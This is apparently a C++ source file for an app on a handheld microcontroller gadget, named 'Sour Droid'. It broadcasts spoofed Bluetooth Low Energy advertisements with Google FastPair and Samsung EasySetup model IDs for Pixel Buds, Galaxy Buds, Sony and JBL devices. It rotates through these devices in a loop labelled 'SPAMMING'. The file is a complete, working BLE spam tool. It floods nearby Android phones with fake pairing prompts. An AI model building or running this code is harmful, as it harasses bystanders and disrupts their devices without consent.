// ============================================================================
// sour_droid.cpp — Google FastPair + Samsung EasySetup BLE spam
// ============================================================================
#include "sour_droid.h"
#include "app.h"
#include "display.h"
#include "sound.h"
#include "ui_design.h"
#include "BLEDevice.h"

// Google FastPair service UUID: 0xFE2C
// Service data = 3-byte model ID
struct DroidDevice { const char* name; uint8_t m0,m1,m2; bool samsung; };
static const DroidDevice _DEVICES[] = {
  {"Pixel Buds Pro",    0x2B, 0x67, 0x7D, false},
  {"Pixel Buds A",      0x00, 0x01, 0xF0, false},
  {"Pixel Watch",       0x00, 0x02, 0x04, false},
  {"Pixel Buds 2",      0xA0, 0x4F, 0x00, false},
  {"WH-1000XM5 (Sony)", 0xCD, 0x82, 0x56, false},
  {"Galaxy Buds Pro",   0x00, 0x00, 0xBB, true },
  {"Galaxy Buds 2",     0x00, 0x00, 0xD8, true },
  {"Galaxy Buds Live",  0x00, 0x00, 0xC2, true },
  {"Galaxy Watch 4",    0x00, 0x01, 0x83, true },
  {"JBL Tune 760NC",    0x72, 0x00, 0x00, false},
};
#define DEV_COUNT (sizeof(_DEVICES)/sizeof(_DEVICES[0]))

static bool        _running=false;
static uint8_t     _curDev=0;
static uint32_t    _count=0;
static BLEAdvertising* _adv=nullptr;

static void _buildFastPair(const DroidDevice& d) {
  BLEAdvertisementData data;
  data.setFlags(0x06);
  // Google FastPair service data: UUID 0xFE2C + 3-byte model ID
  std::string sd;
  sd+=(char)0x2C; sd+=(char)0xFE;  // UUID 0xFE2C little-endian
  sd+=(char)d.m0; sd+=(char)d.m1; sd+=(char)d.m2;
  data.setServiceData(BLEUUID((uint16_t)0xFE2C), sd);

  if(d.samsung) {
    // Samsung EasySetup: service UUID 0xFD5A
    std::string ss; ss+=(char)0x01; ss+=(char)d.m2;
    data.setServiceData(BLEUUID((uint16_t)0xFD5A), ss);
  }
  _adv->setAdvertisementData(data);
}

static void _drawUI() {
  tftFillRect(0,STATUS_BAR_H,SCREEN_WIDTH,SCREEN_HEIGHT-STATUS_BAR_H,COLOR_BLACK);
  drawAppHeader("SOUR DROID");
  tftFillRect(0,STATUS_BAR_H+HEADER_H-2,SCREEN_WIDTH,2,RGB565(80,180,80));

  uint16_t cy=CONTENT_Y+10;
  display.setTextSize(1); display.setTextColor(TEXT_MUTED);
  display.setCursor(20,cy); display.print("Broadcasting:");
  cy+=14;
  display.setTextSize(2); display.setTextColor(_running?RGB565(80,200,80):TEXT_SECONDARY);
  display.setCursor(20,cy); display.print(_DEVICES[_curDev].name); cy+=24;

  display.setTextSize(1); display.setTextColor(_DEVICES[_curDev].samsung?RGB565(0,150,255):RGB565(80,200,80));
  display.setCursor(20,cy); display.print(_DEVICES[_curDev].samsung?"Samsung EasySetup":"Google FastPair"); cy+=18;

  display.setTextColor(TEXT_MUTED); display.setCursor(20,cy); display.print("Packets:"); cy+=14;
  display.setTextSize(2); display.setTextColor(TEXT_PRIMARY);
  char buf[12]; snprintf(buf,sizeof(buf),"%lu",_count);
  display.setCursor(20,cy); display.print(buf); cy+=28;

  display.setTextSize(1);
  uint16_t sc=_running?RGB565(80,180,80):BG_SEPARATOR;
  display.fillRoundRect(20,cy,80,18,5,sc);
  display.setTextColor(_running?COLOR_BLACK:TEXT_MUTED);
  display.setCursor(30,cy+5); display.print(_running?"SPAMMING":"STOPPED");

  display.setTextColor(TEXT_MUTED); display.setCursor(4,SCREEN_HEIGHT-12);
  display.print("MID=start/stop  ROT=device  DN=back");
  drawStatusBar();
}

static void _enter(){
  _running=false;_curDev=0;_count=0;
  // BLEDevice::init() called once globally in setup() — don't reinit here
  _adv=BLEDevice::getAdvertising();
  _adv->setMinInterval(0x20);_adv->setMaxInterval(0x20);
  _drawUI();
}

static void _update(BtnEvent e){
  if(e==BTN_DN_TAP||e==BTN_BACK){if(_running){_adv->stop();_running=false;}appExit();return;}
  if(e==BTN_MID_TAP){_running=!_running;if(!_running)_adv->stop();soundClick();_drawUI();return;}
  if(e==BTN_ENC_CW){_curDev=(_curDev+1)%DEV_COUNT;_drawUI();return;}
  if(e==BTN_ENC_CCW){_curDev=(_curDev+DEV_COUNT-1)%DEV_COUNT;_drawUI();return;}
  if(_running){
    _buildFastPair(_DEVICES[_curDev]);
    _adv->start();delay(80);_adv->stop();delay(20);
    _count++;
    if(_count%25==0){_curDev=(_curDev+1)%DEV_COUNT;_drawUI();}
    else{
      tftFillRect(20,CONTENT_Y+66,200,22,COLOR_BLACK);
      display.setTextSize(2);display.setTextColor(TEXT_PRIMARY);
      char buf[12];snprintf(buf,sizeof(buf),"%lu",_count);
      display.setCursor(20,CONTENT_Y+66);display.print(buf);
    }
  }
}
static void _exit(){if(_adv&&_running){_adv->stop();_running=false;}}
const App appSourDroid={"Sour Droid",_enter,_update,_exit};
